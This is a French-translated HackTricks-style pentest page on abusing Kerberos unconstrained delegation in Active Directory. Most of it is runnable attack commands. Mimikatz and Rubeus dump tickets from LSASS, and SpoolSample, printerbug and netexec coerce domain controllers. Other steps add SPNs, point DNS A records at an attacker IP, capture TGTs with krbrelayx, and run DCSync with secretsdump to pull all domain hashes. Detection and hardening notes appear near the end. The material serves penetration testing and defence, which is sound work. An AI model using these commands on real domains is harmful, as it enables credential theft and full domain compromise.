# <span class="translation-source-anchor" id="unconstrained-delegation"></span>Délégation non contrainte

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="unconstrained-delegation-1"></span>Délégation sans contrainte

Il s’agit d’une fonctionnalité qu’un administrateur de domaine peut activer sur n’importe quel **ordinateur** du domaine. Ainsi, chaque fois qu’un **utilisateur ouvre une session** sur l’ordinateur, une **copie du TGT** de cet utilisateur est **envoyée dans le TGS** fourni par le contrôleur de domaine **et enregistrée en mémoire dans LSASS**. Ainsi, si vous disposez de privilèges d’administrateur sur la machine, vous pourrez **extraire les tickets et usurper l’identité des utilisateurs** sur n’importe quelle machine.

Ainsi, si un administrateur de domaine ouvre une session sur un ordinateur où la fonctionnalité « Délégation sans contrainte » est activée et que vous disposez de privilèges d’administrateur local sur cette machine, vous pourrez extraire le ticket et usurper l’identité de l’administrateur de domaine n’importe où (élévation de privilèges dans le domaine).

Vous pouvez **rechercher les objets ordinateur dotés de cet attribut** en vérifiant si l’attribut [userAccountControl](<https://msdn.microsoft.com/en-us/library/ms680832(v=vs.85).aspx>) contient [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>). Vous pouvez le faire avec un filtre LDAP « (userAccountControl:1.2.840.113556.1.4.803:=524288) », comme le fait powerview :

```bash
# List unconstrained computers
## Powerview
## A DCs always appear and might be useful to attack a DC from another compromised DC from a different domain (coercing the other DC to authenticate to it)
Get-DomainComputer –Unconstrained –Properties name
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)'

## ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))" --attributes samaccountname,dnshostname,operatingsystem

# Export tickets with Mimikatz
## Access LSASS memory
privilege::debug
sekurlsa::tickets /export #Recommended way
kerberos::list /export #Another way

# Monitor logins and export new tickets
## Doens't access LSASS memory directly, but uses Windows APIs
Rubeus.exe dump
Rubeus.exe monitor /interval:10 [/filteruser:<username>] #Check every 10s for new TGTs
```

Chargez en mémoire le ticket de l’administrateur (ou de l’utilisateur victime) avec **Mimikatz** ou **Rubeus pour un** [**Pass the Ticket**](pass-the-ticket.md).\
Plus d’informations : [https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)<sup>[[2]](#references)</sup>\
[**En savoir plus sur la délégation sans contrainte sur ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="force-authentication"></span>**Forcer l’authentification**

Si un attaquant parvient à **compromettre un ordinateur autorisé pour la « délégation sans contrainte »**, il pourrait **tromper** un **serveur d’impression** pour qu’il s’y **connecte automatiquement** , **en enregistrant un TGT** dans la mémoire du serveur.\
L’attaquant pourrait alors lancer une **attaque Pass the Ticket pour usurper l’identité** du compte d’ordinateur du serveur d’impression.

Pour faire en sorte qu’un serveur d’impression se connecte à une machine, vous pouvez utiliser [**SpoolSample**](https://github.com/leechristensen/SpoolSample) :

```bash
.\SpoolSample.exe <printmachine> <unconstrinedmachine>
```

Si le TGT provient d’un contrôleur de domaine, vous pourriez lancer une [**attaque DCSync**](acl-persistence-abuse/index.html#dcsync) et obtenir tous les hachages du contrôleur de domaine.\
[**Plus d’informations sur cette attaque sur ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)<sup>[[10]](#references)</sup>

Découvrez ici d’autres moyens de **forcer une authentification :**


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

Tout autre mécanisme de coercition qui amène la victime à s’authentifier auprès de votre hôte configuré pour la délégation sans contrainte à l’aide de **Kerberos** fonctionne également. Dans les environnements modernes, cela consiste souvent à remplacer le flux PrinterBug classique par **PetitPotam**, **DFSCoerce**, **ShadowCoerce**, **MS-EVEN** ou un mécanisme de coercition fondé sur **WebClient/WebDAV**, selon la surface RPC accessible.

### <span class="translation-source-anchor" id="abusing-a-userservice-account-with-unconstrained-delegation"></span>Abuser d’un compte utilisateur/de service avec une délégation sans contrainte

La délégation sans contrainte ne se limite **pas aux objets ordinateur**. Un **compte utilisateur/de service** peut également être configuré avec l’indicateur `TRUSTED_FOR_DELEGATION`. Dans ce cas, en pratique, le compte doit recevoir des tickets de service Kerberos pour un **SPN dont il est propriétaire**.

Cela ouvre la voie à deux méthodes offensives très courantes :

1. Vous compromettez le mot de passe/hash du **compte utilisateur** avec délégation sans restriction, puis **ajoutez un SPN** à ce même compte.
2. Le compte possède déjà un ou plusieurs SPN, mais l’un d’eux pointe vers un **nom d’hôte obsolète ou décommissionné** ; recréer l’**enregistrement DNS A** manquant suffit à détourner le flux d’authentification sans modifier l’ensemble des SPN.<sup>[[8]](#references)</sup>

Procédure minimale sous Linux :

```bash
# 1) Find unconstrained-delegation users and their SPNs
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)' -Properties serviceprincipalname | ? {$_.serviceprincipalname}
findDelegation.py -target-domain <DOMAIN_FQDN> <DOMAIN>/<USER>:'<PASS>'

# 2) If needed, add a listener SPN to the compromised unconstrained user
python3 addspn.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -s 'HOST/kud-listener.<DOMAIN_FQDN>' --target-type samname <DC_IP>

# 3) Make the hostname resolve to your attacker box
python3 dnstool.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -r 'kud-listener.<DOMAIN_FQDN>' -a add -t A -d <ATTACKER_IP> <DC_IP>

# 4) Start krbrelayx with the unconstrained user's Kerberos material
#    For user accounts, the salt is usually UPPERCASE_REALM + samAccountName
python3 krbrelayx.py --krbsalt '<DOMAIN_FQDN_UPPERCASE>svc_kud' --krbpass '<PASS>' -dc-ip <DC_IP>

# 5) Coerce the DC/target server to authenticate to the SPN you own
python3 printerbug.py '<DOMAIN>/svc_kud:<PASS>'@<DC_FQDN> kud-listener.<DOMAIN_FQDN>
# Or swap the coercion primitive for PetitPotam / DFSCoerce / Coercer if needed

# 6) Reuse the captured ccache for DCSync or lateral movement
KRB5CCNAME=DC1\\$@<DOMAIN_FQDN>_krbtgt@<DOMAIN_FQDN>.ccache \
  secretsdump.py -k -no-pass -just-dc <DOMAIN_FQDN>/ -dc-ip <DC_IP>
```

Notes:

- Cette méthode est particulièrement utile lorsque le principal sans restriction est un **compte de service** et que vous ne disposez que de ses identifiants, sans exécution de code sur un hôte joint au domaine.
- Si l’utilisateur cible possède déjà un **SPN obsolète**, recréer l’**enregistrement DNS** correspondant peut être moins bruyant que d’ajouter un nouveau SPN dans AD.
- Les techniques récentes centrées sur Linux utilisent `addspn.py`, `dnstool.py`, `krbrelayx.py` et une primitive de coercition ; vous n’avez pas besoin d’intervenir sur un hôte Windows pour mener la chaîne à bien.

### <span class="translation-source-anchor" id="abusing-unconstrained-delegation-with-an-attacker-created-computer"></span>Abus de la délégation sans restriction avec un ordinateur créé par l’attaquant

Les domaines modernes ont souvent `MachineAccountQuota > 0` (10 par défaut), ce qui permet à tout principal authentifié de créer jusqu’à N objets ordinateur. Si vous disposez également du privilège de jeton `SeEnableDelegationPrivilege` (ou de droits équivalents), vous pouvez configurer l’ordinateur nouvellement créé comme étant approuvé pour la délégation sans restriction et récupérer les TGT entrants de systèmes privilégiés.<sup>[[1]](#references)</sup>

Déroulement général :

1) Créez un ordinateur que vous contrôlez

```bash
# Impacket addcomputer.py (any authenticated user if MachineAccountQuota > 0)
addcomputer.py -computer-name <FAKEHOST> -computer-pass '<Strong.Passw0rd>' -dc-ip <DC_IP> <DOMAIN>/<USER>:'<PASS>'
```

2) Faites en sorte que le faux nom d’hôte puisse être résolu au sein du domaine

```bash
# krbrelayx dnstool.py - add an A record for the host FQDN to point to your listener IP
python3 dnstool.py -u '<DOMAIN>\\<FAKEHOST>$' -p '<Strong.Passw0rd>' \
  --action add --record <FAKEHOST>.<DOMAIN_FQDN> --type A --data <ATTACKER_IP> \
  -dns-ip <DC_IP> <DC_FQDN>
```

3) Activez la délégation sans restriction sur l’ordinateur contrôlé par l’attaquant

```bash
# Requires SeEnableDelegationPrivilege (commonly held by domain admins or delegated admins)
# BloodyAD example
bloodyAD -d <DOMAIN_FQDN> -u <USER> -p '<PASS>' --host <DC_FQDN> add uac '<FAKEHOST>$' -f TRUSTED_FOR_DELEGATION
```

Pourquoi cela fonctionne : avec la délégation sans restriction, le LSA d’un ordinateur sur lequel la délégation est activée met en cache les TGT entrants. Si vous incitez un contrôleur de domaine ou un serveur privilégié à s’authentifier auprès de votre faux hôte, son TGT machine y sera stocké et pourra être exporté.

4) Démarrez krbrelayx en mode export et préparez les éléments Kerberos

```bash
# Older labs often use RC4/NT hashes, but modern domains frequently negotiate AES for machine accounts.
# Prefer supplying the AES key directly, or derive it from the known password+salt if needed.
python3 krbrelayx.py --aesKey <AES256_KEY> -dc-ip <DC_IP>

# Alternative if you know the password and correct Kerberos salt:
python3 krbrelayx.py --krbpass '<Strong.Passw0rd>' --krbsalt '<CASE_SENSITIVE_SALT>' -dc-ip <DC_IP>
```

5) Forcez le contrôleur de domaine/les serveurs à s’authentifier auprès de votre faux hôte

```bash
# netexec (CME fork) coerce_plus module supports multiple coercion vectors
# Common options: METHOD=PrinterBug|PetitPotam|DFSCoerce|MSEven
netexec smb <DC_FQDN> -u '<FAKEHOST>$' -p '<Strong.Passw0rd>' -M coerce_plus -o LISTENER=<FAKEHOST>.<DOMAIN_FQDN> METHOD=PrinterBug
```

krbrelayx enregistrera des fichiers ccache lorsqu’une machine s’authentifie, par exemple :

```
Got ticket for DC1$@DOMAIN.TLD [krbtgt@DOMAIN.TLD]
Saving ticket in DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache
```

6) Utilisez le TGT machine du contrôleur de domaine capturé pour effectuer une opération DCSync

```bash
# Create a krb5.conf for the realm (netexec helper)
netexec smb <DC_FQDN> --generate-krb5-file krb5.conf
sudo tee /etc/krb5.conf < krb5.conf

# Use the saved ccache to DCSync (netexec helper)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  netexec smb <DC_FQDN> --use-kcache --ntds

# Alternatively with Impacket (Kerberos from ccache)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  secretsdump.py -just-dc -k -no-pass <DOMAIN>/ -dc-ip <DC_IP>
```

Remarques et prérequis :

- `MachineAccountQuota > 0` permet la création d’ordinateurs sans privilèges ; sinon, des droits explicites sont nécessaires.
- Définir `TRUSTED_FOR_DELEGATION` sur un ordinateur nécessite `SeEnableDelegationPrivilege` (ou des droits d’administrateur du domaine).
- Assurez-vous que la résolution de noms pointe vers votre faux hôte (enregistrement DNS A), afin que le contrôleur de domaine puisse le joindre par son FQDN.
- La coercition nécessite un vecteur exploitable (PrinterBug/MS-RPRN, EFSRPC/PetitPotam, DFSCoerce, MS-EVEN, etc.). Désactivez-les sur les contrôleurs de domaine si possible.
- Si le compte victime est marqué comme **« Le compte est sensible et ne peut pas être délégué »** ou est membre de **Protected Users**, le TGT transmis ne sera pas inclus dans le ticket de service ; cette chaîne ne permettra donc pas d’obtenir un TGT réutilisable.<sup>[[9]](#references)</sup>
- Si **Credential Guard** est activé sur le client/serveur qui s’authentifie, Windows bloque la **délégation Kerberos non contrainte**, ce qui peut faire échouer, du point de vue d’un opérateur, des chemins de coercition pourtant valides.

Idées de détection et de renforcement de la sécurité :

- Déclenchez une alerte pour l’ID d’événement 4741 (création d’un compte ordinateur) et les ID 4742/4738 (modification d’un compte ordinateur/utilisateur) lorsque `TRUSTED_FOR_DELEGATION` est défini dans l’UAC.
- Surveillez les ajouts inhabituels d’enregistrements DNS A dans la zone du domaine.
- Surveillez les pics d’événements 4768/4769 provenant d’hôtes inattendus et les authentifications auprès d’un contrôleur de domaine depuis des hôtes qui n’en sont pas.
- Limitez `SeEnableDelegationPrivilege` à un ensemble minimal de comptes, définissez `MachineAccountQuota=0` lorsque c’est possible et désactivez le service Spouleur d’impression sur les contrôleurs de domaine. Appliquez la signature LDAP et la liaison de canal.

### <span class="translation-source-anchor" id="mitigation"></span>Atténuation

- Limitez les ouvertures de session des comptes DA/Admin à des services spécifiques
- Cochez « Le compte est sensible et ne peut pas être délégué » pour les comptes privilégiés.

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [HTB: Delegate — Identifiants SYSVOL → Kerberoast ciblé → Délégation non contrainte → DCSync pour obtenir les droits DA](https://0xdf.gitlab.io/2025/09/12/htb-delegate.html)
- [2] [harmj0y – S4U2Pwnage](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)
- [3] [ired.team – Compromission de domaine par délégation non restreinte](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)
- [4] [krbrelayx](https://github.com/dirkjanm/krbrelayx)
- [5] [Impacket addcomputer.py](https://github.com/fortra/impacket)
- [6] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [7] [netexec (fork de CME)](https://github.com/Pennyw0rth/NetExec)
- [8] [Praetorian – Délégation non contrainte dans Active Directory](https://www.praetorian.com/blog/unconstrained-delegation-active-directory/)
- [9] [Microsoft Learn – Groupe de sécurité Utilisateurs protégés](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group)
- [10] [ired.team – Compromission de domaine via un serveur d’impression de contrôleur de domaine et la délégation Kerberos](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)

{{#include ../../banners/hacktricks-training.md}}
